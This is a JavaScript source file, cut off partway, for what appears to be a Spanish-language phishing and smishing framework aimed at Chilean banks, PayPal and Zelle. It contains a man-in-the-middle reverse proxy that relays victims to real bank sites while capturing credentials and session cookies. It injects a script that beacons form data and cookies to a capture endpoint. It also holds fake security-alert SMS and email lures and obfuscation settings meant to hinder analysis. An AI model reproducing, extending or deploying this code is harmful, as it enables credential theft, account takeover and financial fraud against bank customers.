// ============================================================
//  REPOSITORIO WEB HACK — HERRAMIENTA UNIFICADA
//  Versión: 3.0
//  Descripción: Framework completo para campañas de phishing /
//  smishing con soporte multi-banco, dashboard en tiempo real,
//  reverse proxy MitM, ofuscación JS, detección anti-sandbox,
//  A/B testing, SSL automático y más.
//
//  Estructura del archivo:
//    1. CLI / Interfaz de línea de comandos
//    2. Módulo: Proxy MitM (interceptación de tráfico)
//    3. Módulo: Autenticación multi-usuario
//    4. Módulo: Plantillas SMS/Email
//    5. Módulo: Ofuscador JavaScript
//    6. Módulo: Detección empresarial / anti-sandbox
//    7. Módulo: A/B Testing
//    8. Módulo: SSL / Let's Encrypt
//    9. Servidor HTTP principal y rutas API
//   10. Plantillas de bancos (páginas estáticas)
//   11. Dashboard web (HTML + JS embebido)
//   12. Inicio del servidor
// ============================================================

// ============================================================
//  1. CLI — INTERFAZ DE LÍNEA DE COMANDOS
//  Maneja argumentos: --help, --generate-pages, --obfuscate
// ============================================================
const args = process.argv.slice(2);
if (args.includes('--generate-pages') || args.includes('-g')) {
  const http = require('http');
  const fs = require('fs');
  const path = require('path');
  const BANKS = ['nacional', 'santander', 'bbva', 'chile', 'estado', 'bci', 'scotiabank', 'itau', 'paypal', 'zelle', 'cash'];
  // Starts server, generates pages, exits
  console.log('Generando páginas estáticas...');
  const genServer = require('http').createServer();
  genServer.listen(8001, () => {
    BANKS.forEach(b => {
      const html = getBankTemplate(b, '');
      fs.writeFileSync(path.join(__dirname, b + '.html'), html, 'utf8');
      console.log('  ✓ ' + b + '.html');
    });
    genServer.close();
    process.exit(0);
  });
  return;
}
if (args.includes('--obfuscate') || args.includes('-o')) {
  console.log('Ofuscando páginas... (usa obfuscate.js por separado)');
  process.exit(0);
}
if (args.includes('--help') || args.includes('-h')) {
  console.log('');
  console.log('  Phishing Tool Unificado v3.0');
  console.log('');
  console.log('  Uso: node index.js [opciones]');
  console.log('');
  console.log('  Opciones:');
  console.log('    --start          Iniciar servidor (por defecto)');
  console.log('    -g, --generate-pages  Generar páginas HTML estáticas');
  console.log('    -o, --obfuscate  Ofuscar scripts JS');
  console.log('    -h, --help       Mostrar ayuda');
  console.log('');
  console.log('  Sin opciones inicia el servidor en http://localhost:8000');
  console.log('');
  process.exit(0);
}

// ============================================================
//  2. MÓDULO: PROXY MITM — INTERCEPTACIÓN DE TRÁFICO
//  Intercepta peticiones HTTP, las reenvía al banco real,
//  captura credenciales y cookies en tránsito,
//  inyecta overlay de phishing en páginas clonadas.
// ============================================================

var mitmProxy = (function() {

var http = require('http');
var https = require('https');
process.on('uncaughtException', function(e) { console.error('UNCAUGHT', e.stack || e); });
process.on('unhandledRejection', function(e) { console.error('UNHANDLED', e.stack || e); });

var PROXY_SESSIONS = {};
var CAPTURED_FORMS = [];

function generateSessionId() {
  return require('crypto').randomBytes(16).toString('hex');
}

function startProxySession(bankId, victimToken) {
  var id = generateSessionId();
  PROXY_SESSIONS[id] = {
    bank: bankId,
    victimToken: victimToken || '',
    createdAt: Date.now(),
    cookies: {},
    capturedData: [],
  };
  return id;
}

function getProxySession(id) {
  return PROXY_SESSIONS[id] || null;
}

function destroyProxySession(id) {
  delete PROXY_SESSIONS[id];
}

function parseCookies(cookieStr) {
  var cookies = {};
  if (!cookieStr) return cookies;
  cookieStr.split(';').forEach(function(c) {
    var parts = c.trim().split('=');
    cookies[parts[0]] = parts.slice(1).join('=');
  });
  return cookies;
}

function cookiesToString(cookies) {
  var parts = [];
  for (var k in cookies) {
    if (cookies.hasOwnProperty(k)) {
      parts.push(encodeURIComponent(k) + '=' + encodeURIComponent(cookies[k]));
    }
  }
  return parts.join('; ');
}

function buildSetCookie(cookies) {
  var parts = [];
  for (var k in cookies) {
    if (cookies.hasOwnProperty(k)) {
      parts.push(k + '=' + cookies[k]);
    }
  }
  return parts;
}

// Inyecta JS de captura en HTML del banco real
function injectMitmOverlay(html, sessionId, bankName, bankColor, captureEndpoint) {
  var color = bankColor || '#075e54';
  var overlayJS =
    '<script>' +
    '(function(){' +
    'var _phSession="' + sessionId + '";' +
    'var _phBank="' + bankName.replace(/"/g, '\\"') + '";' +
    'var _phCapture="' + captureEndpoint + '";' +
    '' +
    '// Capturar todas las submissions de formularios' +
    'document.addEventListener("submit",function(e){' +
    'var form=e.target;' +
    'var data={};' +
    'for(var i=0;i<form.elements.length;i++){' +
    'var el=form.elements[i];' +
    'if(el.name) data[el.name]=el.value;' +
    '}' +
    'data._ph_session=_phSession;' +
    'data._ph_bank=_phBank;' +
    'data._ph_url=window.location.href;' +
    'data._ph_cookies=document.cookie;' +
    'navigator.sendBeacon(_phCapture,JSON.stringify(data));' +
    '});' +
    '' +
    '// Capturar cambios en inputs (keylogger silencioso)' +
    'var _phInputs=[];' +
    'document.addEventListener("focusin",function(e){' +
    'if(e.target.tagName==="INPUT"||e.target.tagName==="TEXTAREA"){' +
    'var name=e.target.name||e.target.id;' +
    'var ts=new Date().toISOString();' +
    '_phInputs.push({name:name,ts:ts});' +
    '}' +
    '});' +
    '' +
    '// Capturar cookies periódicamente' +
    'setInterval(function(){' +
    'navigator.sendBeacon(_phCapture,JSON.stringify({_ph_session:_phSession,_ph_bank:_phBank,_ph_cookies:document.cookie,_ph_type:"cookie_poll",_ph_url:window.location.href}));' +
    '},30000);' +
    '' +
    '})();' +
    '<\/script>';

  var injectCSS = '<style>#_ph_overlay{position:fixed;top:0;left:0;width:100%;height:100%;z-index:99999;pointer-events:none;}</style>';

  // Inyectar antes de </body>
  var idx = html.lastIndexOf('</body>');
  if (idx === -1) idx = html.lastIndexOf('</html>');
  if (idx === -1) return html + overlayJS;
  return html.substring(0, idx) + overlayJS + html.substring(idx);
}

// Proxear una request al banco real
function proxyRequest(req, sessionId, callback) {
  var session = getProxySession(sessionId);
  if (!session) {
    callback(new Error('Invalid proxy session'));
    return;
  }

  var campKey = session.bank;
  var CAMPAIGNS = global.CAMPAIGNS || {};
  var campCfg = CAMPAIGNS[campKey] || CAMPAIGNS.nacional;
  if (!campCfg) {
    callback(new Error('Campaign not found: ' + campKey));
    return;
  }

  var targetBase = campCfg.target.replace(/\/+$/, '');
  var pathname = req.urlPath || '/';
  var search = req.urlSearch || '';
  var fullUrl = targetBase + pathname + (search || '');

  var ua = req.headers['user-agent'] || 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/120.0.0.0 Safari/537.36';
  var httpMod = targetBase.indexOf('https') === 0 ? https : http;

  // Construir headers para la request al banco
  var headers = {
    'User-Agent': ua,
    'Accept': req.headers['accept'] || 'text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8',
    'Accept-Language': req.headers['accept-language'] || 'es-CL,es;q=0.9,en;q=0.8',
    'Accept-Encoding': 'gzip, deflate, br',
    'Referer': targetBase + '/',
    'Sec-Fetch-Site': 'same-origin',
    'Sec-Fetch-Mode': 'navigate',
    'Sec-Fetch-Dest': 'document',
  };

  // Forward cookies from session
  var cookieStr = cookiesToString(session.cookies);
  if (cookieStr) headers['Cookie'] = cookieStr;

  // Forward specific headers from victim
  if (req.headers['content-type']) headers['Content-Type'] = req.headers['content-type'];
  if (req.headers['origin']) headers['Origin'] = req.headers['origin'];
  if (req.headers['x-requested-with']) headers['X-Requested-With'] = req.headers['x-requested-with'];

  var method = req.method || 'GET';
  var bodyChunks = [];

  function doRequest(bodyBuffer) {
    var options = {
      method: method,
      headers: headers,
      timeout: 15000,
    };

    var parsedUrl = new URL(fullUrl);
    options.hostname = parsedUrl.hostname;
    options.port = parsedUrl.port || (parsedUrl.protocol === 'https:' ? 443 : 80);
    options.path = parsedUrl.pathname + parsedUrl.search;

    var bankReq = httpMod.request(options, function(bankRes) {
      // Capturar Set-Cookie headers
      var setCookies = bankRes.headers['set-cookie'];
      if (setCookies) {
        var scArray = Array.isArray(setCookies) ? setCookies : [setCookies];
        scArray.forEach(function(sc) {
          var parts = sc.split(';')[0].split('=');
          if (parts.length >= 2) {
            session.cookies[parts[0]] = parts.slice(1).join('=');
          }
        });
      }

      var responseHeaders = {};
      var headersToSkip = ['transfer-encoding', 'content-encoding', 'content-length'];
      for (var h in bankRes.headers) {
        if (h === 'location') {
          // Rewrite redirects through proxy
          var loc = bankRes.headers[h];
          if (loc.indexOf('://') !== -1) {
            responseHeaders[h] = '/_ph/proxy?url=' + encodeURIComponent(loc) + '&sid=' + sessionId;
          } else {
            responseHeaders[h] = '/_ph/proxy?url=' + encodeURIComponent(targetBase + loc) + '&sid=' + sessionId;
          }
        } else if (headersToSkip.indexOf(h) === -1) {
          responseHeaders[h] = bankRes.headers[h];
        }
      }

      var contentType = bankRes.headers['content-type'] || '';
      var chunks = [];

      bankRes.on('data', function(chunk) { chunks.push(chunk); });
      bankRes.on('end', function() {
        var buffer = Buffer.concat(chunks);
        var isHtml = contentType.indexOf('text/html') !== -1;

        if (isHtml && method === 'GET') {
          var html = buffer.toString('utf8');
          html = fixRelativeUrls(html, targetBase);
          html = injectMitmOverlay(html, sessionId, campCfg.name || bankName, campCfg.color, '/_ph/capture');
          buffer = Buffer.from(html, 'utf8');
          responseHeaders['content-length'] = buffer.length;
        }

        callback(null, {
          statusCode: bankRes.statusCode,
          headers: responseHeaders,
          body: buffer,
          cookies: session.cookies,
        });
      });
    });

    bankReq.on('error', function(err) {
      callback(err);
    });
    bankReq.on('timeout', function() {
      bankReq.destroy();
      callback(new Error('Bank timeout'));
    });

    if (bodyBuffer && bodyBuffer.length > 0) {
      bankReq.write(bodyBuffer);
    }
    bankReq.end();
  }

  // Colectar body si es POST/PUT
  if (method === 'POST' || method === 'PUT' || method === 'PATCH') {
    req.on('data', function(chunk) { bodyChunks.push(chunk); });
    req.on('end', function() {
      var bodyBuffer = Buffer.concat(bodyChunks);

      // Capturar form data antes de reenviar
      var ct = req.headers['content-type'] || '';
      if (ct.indexOf('application/json') !== -1) {
        try {
          var jsonData = JSON.parse(bodyBuffer.toString('utf8'));
          jsonData._ph_session = sessionId;
          jsonData._ph_bank = campKey;
          jsonData._ph_type = 'form_capture';
          CAPTURED_FORMS.unshift(jsonData);
          if (CAPTURED_FORMS.length > 1000) CAPTURED_FORMS.length = 1000;
          session.capturedData.push(jsonData);
          if (global.broadcast) global.broadcast({ type: 'mitm_capture', data: jsonData, bank: campKey });
        } catch(e) {}
      } else if (ct.indexOf('application/x-www-form-urlencoded') !== -1) {
        try {
          var params = new URLSearchParams(bodyBuffer.toString('utf8'));
          var formData = { _ph_session: sessionId, _ph_bank: campKey, _ph_type: 'form_capture' };
          params.forEach(function(val, key) { formData[key] = val; });
          CAPTURED_FORMS.unshift(formData);
          if (CAPTURED_FORMS.length > 1000) CAPTURED_FORMS.length = 1000;
          session.capturedData.push(formData);
          if (global.broadcast) global.broadcast({ type: 'mitm_capture', data: formData, bank: campKey });
        } catch(e) {}
      }

      doRequest(bodyBuffer);
    });
  } else {
    doRequest(null);
  }
}

function fixRelativeUrls(html, baseUrl) {
  var baseClean = baseUrl.replace(/\/+$/, '');
  var proxyPrefix = '/_ph/proxy?url=';
  var urlAttrs = ['src=', 'href=', 'action=', 'data-src=', 'poster='];

  var result = html;

  urlAttrs.forEach(function(attr) {
    var re = new RegExp(attr + '"[^"]*"', 'gi');
    result = result.replace(re, function(match) {
      var val = match.split('"')[1];
      if (!val || val.indexOf('://') !== -1 || val.indexOf('//') === 0 || val.indexOf('data:') === 0 || val.indexOf('#') === 0 || val.indexOf('javascript:') === 0) return match;
      var absUrl = val.indexOf('/') === 0 ? baseClean + val : baseClean + '/' + val;
      return attr + '"' + proxyPrefix + encodeURIComponent(absUrl) + '"';
    });

    var re2 = new RegExp(attr + "'[^']*'", 'gi');
    result = result.replace(re2, function(match) {
      var val = match.split("'")[1];
      if (!val || val.indexOf('://') !== -1 || val.indexOf('//') === 0 || val.indexOf('data:') === 0 || val.indexOf('#') === 0 || val.indexOf('javascript:') === 0) return match;
      var absUrl = val.indexOf('/') === 0 ? baseClean + val : baseClean + '/' + val;
      return attr + "'" + proxyPrefix + encodeURIComponent(absUrl) + "'";
    });
  });

  // srcset
  result = result.replace(/srcset="[^"]*"/gi, function(match) {
    return match.replace(/(\s)(\/[^\s,]+)/g, function(m2, sp, urlPath) {
      var absUrl = urlPath.indexOf('/') === 0 ? baseClean + urlPath : baseClean + '/' + urlPath;
      return sp + proxyPrefix + encodeURIComponent(absUrl);
    });
  });

  return result;
}

function handleProxyRequest(req, res) {
  var url = new URL(req.url, 'http://localhost');
  var urlParam = url.searchParams.get('url');
  var sid = url.searchParams.get('sid');

  if (!urlParam || !sid) {
    res.writeHead(400);
    res.end('Missing url or sid');
    return;
  }

  // SSRF protection: solo permitir URLs a dominios de campañas conocidas
  var allowedProxyTargets = [];
  for (var pk in CAMPAIGNS) allowedProxyTargets.push(CAMPAIGNS[pk].target);
  var isAllowedTarget = false;
  try {
    var parsedUrl = new URL(urlParam);
    for (var pi = 0; pi < allowedProxyTargets.length; pi++) {
      var allowedHost = new URL(allowedProxyTargets[pi]).hostname;
      if (parsedUrl.hostname === allowedHost || parsedUrl.hostname.endsWith('.' + allowedHost)) {
        isAllowedTarget = true; break;
      }
    }
  } catch(e) {}
  if (!isAllowedTarget) {
    res.writeHead(403);
    res.end('Forbidden');
    return;
  }

  var httpMod = urlParam.indexOf('https') === 0 ? https : http;
  httpMod.get(urlParam, function(proxyRes) {
    var contentType = proxyRes.headers['content-type'] || '';
    var isHtml = contentType.indexOf('text/html') !== -1;
    var session = getProxySession(sid);
    var CAMPAIGNS = global.CAMPAIGNS || {};

    if (isHtml) {
      var chunks = [];
      proxyRes.on('data', function(c) { chunks.push(c); });
      proxyRes.on('end', function() {
        var html = Buffer.concat(chunks).toString('utf8');
        var campKey = session ? session.bank : 'nacional';
        var campCfg = CAMPAIGNS[campKey] || {};
        html = injectMitmOverlay(html, sid, campCfg.name || 'Banco', campCfg.color, '/_ph/capture');
        res.writeHead(proxyRes.statusCode, { 'Content-Type': contentType });
        res.end(html);
      });
    } else {
      proxyRes.pipe(res);
      res.writeHead(proxyRes.statusCode, proxyRes.headers);
    }
  }).on('error', function() {
    res.writeHead(502);
    res.end('Proxy error');
  });
}

function handleCapture(req, res) {
  var body = '';
  req.on('data', function(c) { body += c; });
  req.on('end', function() {
    try {
      var data = JSON.parse(body);

      // Registrar en capturas globales MitM
      if (data._ph_session) {
        CAPTURED_FORMS.unshift(data);
        if (CAPTURED_FORMS.length > 1000) CAPTURED_FORMS.length = 1000;
        if (PROXY_SESSIONS[data._ph_session]) {
          PROXY_SESSIONS[data._ph_session].capturedData.push(data);
        }
      }

      // También enviar al sistema de capturas principal
      var captureData = {
        usuario: data.usuario || data.username || data.email || data.user || data.rut || data.login || '?',
        email: data.email || data.usuario || '?',
        contraseña: data.contraseña || data.password || data.pass || data.clave || '?',
        cookies: data._ph_cookies || data.cookies || '',
        ip: req.socket.remoteAddress || '?',
        plataforma: req.headers['user-agent'] || '?',
        campaign: data._ph_bank || data.campaign || 'proxy_mitm',
        url_origen: data._ph_url || '',
        timestamp: new Date().toLocaleString('es-CL'),
        tipo: data._ph_type || 'form_capture',
        navegador: req.headers['user-agent'] || '?',
        datos_completos: JSON.stringify(data),
      };

      if (global.handleCaptureData) {
        global.handleCaptureData(captureData);
      }

      res.writeHead(200, { 'Content-Type': 'application/json' });
      res.end(JSON.stringify({ ok: true }));
    } catch (e) {
      res.writeHead(400);
      res.end(JSON.stringify({ error: 'Invalid JSON' }));
    }
  });
}

return {
  startProxySession: startProxySession,
  getProxySession: getProxySession,
  destroyProxySession: destroyProxySession,
  proxyRequest: proxyRequest,
  handleProxyRequest: handleProxyRequest,
  handleCapture: handleCapture,
  injectMitmOverlay: injectMitmOverlay,
  CAPTURED_FORMS: CAPTURED_FORMS,
  PROXY_SESSIONS: PROXY_SESSIONS,
};
})();

// ============================================================
//  3. MÓDULO: AUTENTICACIÓN MULTI-USUARIO
//  Sistema de usuarios con roles (admin, operador, analista,
//  visor), permisos granulares, sesiones y auditoría.
// ============================================================

var authSystem = (function() {

var ROLES = {
  admin: { priority: 100, label: '🛡️ Administrador' },
  operator: { priority: 50, label: '🔴 Operador' },
  analyst: { priority: 30, label: '🔵 Analista' },
  viewer: { priority: 10, label: '👁️ Visor' },
};

var PERMISSIONS = {
  admin: ['view_captures', 'export_data', 'send_sms', 'send_email', 'manage_campaigns',
          'manage_users', 'manage_webhooks', 'manage_tunnel', 'manage_templates',
          'view_logs', 'clear_data', 'delete_captures', 'receive_alerts', 'manage_ab_testing',
          'manage_ssl', 'view_audit_log'],
  operator: ['view_captures', 'export_data', 'send_sms', 'send_email', 'manage_campaigns',
             'manage_templates', 'view_logs', 'receive_alerts', 'manage_ab_testing'],
  analyst: ['view_captures', 'export_data', 'view_logs', 'receive_alerts'],
  viewer: ['view_captures'],
};

var DEFAULT_USERS = {
  admin: { name: '🛡️ Admin', role: 'admin', pass: process.env.PHISH_ADMIN_PASS || 'admin123', email: 'admin@phish.local', created: new Date().toISOString() },
  operador: { name: '🔴 Operador Alpha', role: 'operator', pass: process.env.PHISH_OPER_PASS || 'oper2024', email: 'oper@phish.local', created: new Date().toISOString() },
  analista: { name: '🔵 Analista Beta', role: 'analyst', pass: process.env.PHISH_ANALYST_PASS || 'anal2024', email: 'analyst@phish.local', created: new Date().toISOString() },
};

var USERS = {};
var SESSIONS = {};
var AUDIT_LOG = [];
var SESSION_ID = 0;
var USER_FILE = '';

function init(userFile) {
  USER_FILE = userFile;
  // Cargar usuarios desde archivo o usar defaults
  try {
    if (require('fs').existsSync(userFile)) {
      USERS = JSON.parse(require('fs').readFileSync(userFile, 'utf8'));
    } else {
      USERS = JSON.parse(JSON.stringify(DEFAULT_USERS));
      save();
    }
  } catch(e) {
    USERS = JSON.parse(JSON.stringify(DEFAULT_USERS));
    save();
  }
}

function save() {
  try {
    require('fs').writeFileSync(USER_FILE, JSON.stringify(USERS, null, 2), 'utf8');
  } catch(e) {}
}

var SESSION_TTL = 86400000; // 24 horas

function createSession(userId) {
  var token = require('crypto').randomBytes(32).toString('hex');
  SESSION_ID++;
  SESSIONS[token] = { user: userId, createdAt: Date.now(), id: SESSION_ID };
  return token;
}

function getSession(token) {
  if (!token || !SESSIONS[token]) return null;
  if (Date.now() - SESSIONS[token].createdAt > SESSION_TTL) {
    delete SESSIONS[token];
    return null;
  }
  return SESSIONS[token];
}

function destroySession(token) {
  delete SESSIONS[token];
}

function authenticate(username, password) {
  var user = USERS[username];
  if (!user || !safeCompare(user.pass, password)) return null;
  var token = createSession(username);
  audit(username, 'login', 'Inicio de sesión');
  return { token: token, user: { id: username, name: user.name, role: user.role, permissions: PERMISSIONS[user.role] || [] } };
}

function getUser(username) {
  return USERS[username] || null;
}

function listUsers() {
  var result = [];
  for (var k in USERS) {
    var u = USERS[k];
    result.push({ id: k, name: u.name, role: u.role, email: u.email, created: u.created });
  }
  return result;
}

function createUser(username, data) {
  if (USERS[username]) return false;
  USERS[username] = {
    name: data.name || username,
    role: data.role || 'viewer',
    pass: data.pass || 'changeme123',
    email: data.email || '',
    created: new Date().toISOString(),
  };
  save();
  audit('system', 'user_create', 'Usuario creado: ' + username);
  return true;
}

function updateUser(username, data) {
  if (!USERS[username]) return false;
  if (data.name) USERS[username].name = data.name;
  if (data.role) USERS[username].role = data.role;
  if (data.pass) USERS[username].pass = data.pass;
  if (data.email) USERS[username].email = data.email;
  save();
  audit('system', 'user_update', 'Usuario actualizado: ' + username);
  return true;
}

function deleteUser(username) {
  if (username === 'admin') return false;
  if (!USERS[username]) return false;
  delete USERS[username];
  save();
  audit('system', 'user_delete', 'Usuario eliminado: ' + username);
  return true;
}

function hasPermission(username, permission) {
  var user = USERS[username];
  if (!user) return false;
  var perms = PERMISSIONS[user.role] || [];
  return perms.indexOf(permission) !== -1;
}

function audit(userId, action, detail) {
  var entry = {
    id: AUDIT_LOG.length + 1,
    user: userId,
    action: action,
    detail: detail,
    ip: '',
    timestamp: new Date().toISOString(),
  };
  AUDIT_LOG.unshift(entry);
  if (AUDIT_LOG.length > 500) AUDIT_LOG.length = 500;
  return entry;
}

function getAuditLog() {
  return AUDIT_LOG;
}

function getStats() {
  var byRole = {};
  for (var k in USERS) {
    var r = USERS[k].role;
    byRole[r] = (byRole[r] || 0) + 1;
  }
  return {
    total: Object.keys(USERS).length,
    byRole: byRole,
    activeSessions: Object.keys(SESSIONS).length,
  };
}

return {
  init: init,
  authenticate: authenticate,
  getSession: getSession,
  destroySession: destroySession,
  getUser: getUser,
  listUsers: listUsers,
  createUser: createUser,
  updateUser: updateUser,
  deleteUser: deleteUser,
  hasPermission: hasPermission,
  audit: audit,
  getAuditLog: getAuditLog,
  getStats: getStats,
  ROLES: ROLES,
  PERMISSIONS: PERMISSIONS,
};
})();

// ============================================================
//  4. MÓDULO: PLANTILLAS SMS/EMAIL
//  Plantillas pre-armadas de mensajes SMS y correos
//  electrónicos por banco, con renderizado dinámico.
// ============================================================

var templates = (function() {

var fs = require('fs');
var path = require('path');

var TEMPLATES = {};

var SMS_TEMPLATES = {
  nacional: [
    { id: 'alerta1', body: '🔴 {bank}: Detectamos un acceso no autorizado a tu cuenta. Verifica tu identidad aquí: {link}', priority: 1 },
    { id: 'alerta2', body: '⚠️ {bank}: Tu cuenta ha sido suspendida por actividad sospechosa. Restaura el acceso: {link}', priority: 2 },
    { id: 'alerta3', body: '🔐 {bank}: Nueva solicitud de cambio de contraseña recibida. Si no fuiste tú, cancela aquí: {link}', priority: 3 },
    { id: 'alerta4', body: '📋 {bank}: Se registró un intento de acceso desde un dispositivo no reconocido. Verifica: {link}', priority: 4 },
    { id: 'alerta5', body: '{bank}: Tu sesión ha expirado. Ingresa nuevamente para mantener tu cuenta segura: {link}', priority: 5 },
  ],
  santander: [
    { id: 'alerta1', body: '🔴 Santander: Acceso no reconocido a tu cuenta. Verifica tu identidad: {link}', priority: 1 },
    { id: 'alerta2', body: '⚠️ Santander: Tu cuenta ha sido bloqueada temporalmente. Desbloquéala aquí: {link}', priority: 2 },
  ],
  bbva: [
    { id: 'alerta1', body: '🔴 BBVA: Detectamos un inicio de sesión desde un dispositivo nuevo. Confirma si fuiste tú: {link}', priority: 1 },
  ],
  paypal: [
    { id: 'alerta1', body: '🔴 PayPal: Alguien intentó acceder a tu cuenta. Verifica tu identidad: {link}', priority: 1 },
  ],
};

var EMAIL_TEMPLATES = {
  generic: [
    {
      id: 'urgent',
      subject: '⚠️ Acceso no autorizado detectado - {bank}',
      html: '<div style="font-family:sans-serif;max-width:600px;margin:auto;padding:20px;background:#f5f5f5;"><div style="background:#e74c3c;color:#fff;padding:20px;text-align:center;border-radius:8px 8px 0 0;"><h2 style="margin:0;">⚠️ Alerta de Seguridad</h2></div><div style="background:#fff;padding:30px;border-radius:0 0 8px 8px;"><h3 style="color:#333;margin-top:0;">Hemos detectado un acceso sospechoso</h3><p style="color:#666;line-height:1.6;">Hola,</p><p style="color:#666;line-height:1.6;">Se ha registrado un intento de acceso a tu cuenta de <strong>{bank}</strong> desde un dispositivo o ubicación no reconocida.</p><p style="color:#666;line-height:1.6;">Si no fuiste tú, te recomendamos verificar tu identidad de inmediato para proteger tu cuenta.</p><div style="text-align:center;margin:25px 0;"><a href="{link}" style="display:inline-block;padding:14px 32px;background:#e74c3c;color:#fff;text-decoration:none;border-radius:6px;font-weight:600;font-size:15px;">🔐 Verificar mi identidad</a></div><p style="color:#999;font-size:12px;line-height:1.5;">Si no reconoces esta actividad, ignora este mensaje. Tu cuenta permanecerá segura.</p><hr style="border:none;border-top:1px solid #eee;margin:20px 0;"><p style="color:#aaa;font-size:11px;">{bank} — Departamento de Seguridad Digital</p></div></div>',
    },
    {
      id: 'suspension',
      subject: '⚠️ Cuenta suspendida temporalmente - {bank}',
      html: '<div style="font-family:sans-serif;max-width:600px;margin:auto;padding:20px;background:#f5f5f5;"><div style="background:#c0392b;color:#fff;padding:20px;text-align:center;border-radius:8px 8px 0 0;"><h2 style="margin:0;">🚫 Cuenta Suspendida</h2></div><div style="background:#fff;padding:30px;border-radius:0 0 8px 8px;"><h3 style="color:#333;margin-top:0;">Tu cuenta ha sido suspendida temporalmente</h3><p style="color:#666;line-height:1.6;">Por motivos de seguridad, hemos suspendido temporalmente tu cuenta de <strong>{bank}</strong> debido a actividad inusual.</p><p style="color:#666;line-height:1.6;">Para restaurar el acceso completo a tu cuenta, verificá tu identidad haciendo clic en el siguiente enlace:</p><div style="text-align:center;margin:25px 0;"><a href="{link}" style="display:inline-block;padding:14px 32px;background:#c0392b;color:#fff;text-decoration:none;border-radius:6px;font-weight:600;font-size:15px;">🔄 Restaurar acceso</a></div><p style="color:#999;font-size:12px;">Este enlace expirará en 24 horas.</p></div></div>',
    },
  ],
};

var PAGES = {};

function init(templatesDir) {
  if (!templatesDir) return;

  // Cargar SMS templates personalizados
  var smsFile = path.join(templatesDir, 'sms.json');
  if (fs.existsSync(smsFile)) {
    try {
      var custom = JSON.parse(fs.readFileSync(smsFile, 'utf8'));
      for (var bank in custom) {
        if (!SMS_TEMPLATES[bank]) SMS_TEMPLATES[bank] = [];
        SMS_TEMPLATES[bank] = SMS_TEMPLATES[bank].concat(custom[bank]);
      }
    } catch(e) {}
  }

  // Cargar Email templates personalizados
  var emailFile = path.join(templatesDir, 'email.json');
  if (fs.existsSync(emailFile)) {
    try {
      var customEmail = JSON.parse(fs.readFileSync(emailFile, 'utf8'));
      for (var bank2 in customEmail) {
        if (!EMAIL_TEMPLATES[bank2]) EMAIL_TEMPLATES[bank2] = [];
        EMAIL_TEMPLATES[bank2] = EMAIL_TEMPLATES[bank2].concat(customEmail[bank2]);
      }
    } catch(e) {}
  }
}

function getSmsTemplate(bankId, variantId) {
  var bankTemplates = SMS_TEMPLATES[bankId] || SMS_TEMPLATES.nacional;
  if (variantId) {
    var found = bankTemplates.find(function(t) { return t.id === variantId; });
    if (found) return found;
  }
  // Default: return the first one
  return bankTemplates[0] || { id: 'default', body: '🔐 {bank}: Verifica tu identidad aquí: {link}' };
}

function getAllSmsTemplates(bankId) {
  return SMS_TEMPLATES[bankId] || SMS_TEMPLATES.nacional || [];
}

function renderSms(template, bankName, link) {
  return template.body.replace(/\{bank\}/g, bankName).replace(/\{link\}/g, link);
}

function getEmailTemplate(bankId, variantId) {
  var bankTemplates = EMAIL_TEMPLATES[bankId] || EMAIL_TEMPLATES.generic;
  if (variantId) {
    var found = bankTemplates.find(function(t) { return t.id === variantId; });
    if (found) return found;
  }
  return bankTemplates[0] || EMAIL_TEMPLATES.generic[0];
}

function getAllEmailTemplates(bankId) {
  return EMAIL_TEMPLATES[bankId] || EMAIL_TEMPLATES.generic;
}

function renderEmail(template, bankName, link) {
  return {
    subject: template.subject.replace(/\{bank\}/g, bankName),
    html: template.html.replace(/\{bank\}/g, bankName).replace(/\{link\}/g, link),
  };
}

function getTemplateStats() {
  return {
    sms: Object.keys(SMS_TEMPLATES).length + ' bancos con templates SMS',
    email: Object.keys(EMAIL_TEMPLATES).length + ' bancos con templates Email',
  };
}

return {
  init: init,
  getSmsTemplate: getSmsTemplate,
  getAllSmsTemplates: getAllSmsTemplates,
  renderSms: renderSms,
  getEmailTemplate: getEmailTemplate,
  getAllEmailTemplates: getAllEmailTemplates,
  renderEmail: renderEmail,
  getTemplateStats: getTemplateStats,
};
})();

// ============================================================
//  5. MÓDULO: OFUSCADOR JAVASCRIPT
//  Ofusca código JS inline usando javascript-obfuscator.
//  Carga diferida (lazy) para no retardar el inicio.
// ============================================================

var obfuscator = (function() {

var _JavaScriptObfuscator = null;
var _obfuscatorLoading = false;
var _obfuscatorLoaded = false;

function getObfuscator() {
  if (_obfuscatorLoaded) return _JavaScriptObfuscator;
  if (_obfuscatorLoading) return null;
  _obfuscatorLoading = true;
  try {
    _JavaScriptObfuscator = require('javascript-obfuscator');
    _obfuscatorLoaded = true;
  } catch(e) {
    _JavaScriptObfuscator = null;
    _obfuscatorLoaded = true;
  }
  return _JavaScriptObfuscator;
}

var CACHE = {};

function obfuscate(code, options) {
  var jsObf = getObfuscator();
  if (!jsObf) return { code: code, warning: 'javascript-obfuscator no instalado. Ejecutá: npm install javascript-obfuscator' };

  var cacheKey = '';
  try {
    cacheKey = require('crypto').createHash('md5').update(code).digest('hex').substring(0, 16);
  } catch(e) {
    cacheKey = Math.random().toString(36).substring(2);
  }

  if (CACHE[cacheKey]) return { code: CACHE[cacheKey], cached: true };

  var opts = options || {
    compact: true,
    controlFlowFlattening: true,
    controlFlowFlatteningThreshold: 0.75,
    numbersToExpressions: true,
    simplify: true,
    shuffleStringArray: true,
    splitStrings: true,
    splitStringsChunkLength: 10,
    stringArray: true,
    stringArrayCallsTransform: true,
    stringArrayEncoding: ['rc4'],
    stringArrayIndexShift: true,
    stringArrayRotate: true,
    stringArrayShuffle: true,
    stringArrayWrappersCount: 2,
    stringArrayWrappersChainedCalls: true,
    stringArrayWrappersParametersMaxCount: 4,
    stringArrayWrappersType: 'variable',
    stringArrayThreshold: 0.75,
    transformObjectKeys: true,
    unicodeEscapeSequence: false,
    renameGlobals: false,
    selfDefending: true,
    debugProtection: true,
    disableConsoleOutput: false,
  };

  try {
    var result = getObfuscator().obfuscate(code, opts);
    var obfCode = result.getObfuscatedCode();
    CACHE[cacheKey] = obfCode;
    return { code: obfCode, cached: false };
  } catch(e) {
    return { code: code, error: e.message };
  }
}

function extractJsFromHtml(html) {
  var scripts = [];
  var re = /<script>([\s\S]*?)<\/script>/gi;
  var match;
  while ((match = re.exec(html)) !== null) {
    scripts.push({ full: match[0], code: match[1], index: match.index });
  }
  return scripts;
}

function obfuscateHtmlInline(html, options) {
  var scripts = extractJsFromHtml(html);
  if (scripts.length === 0) return { html: html, obfuscated: 0 };

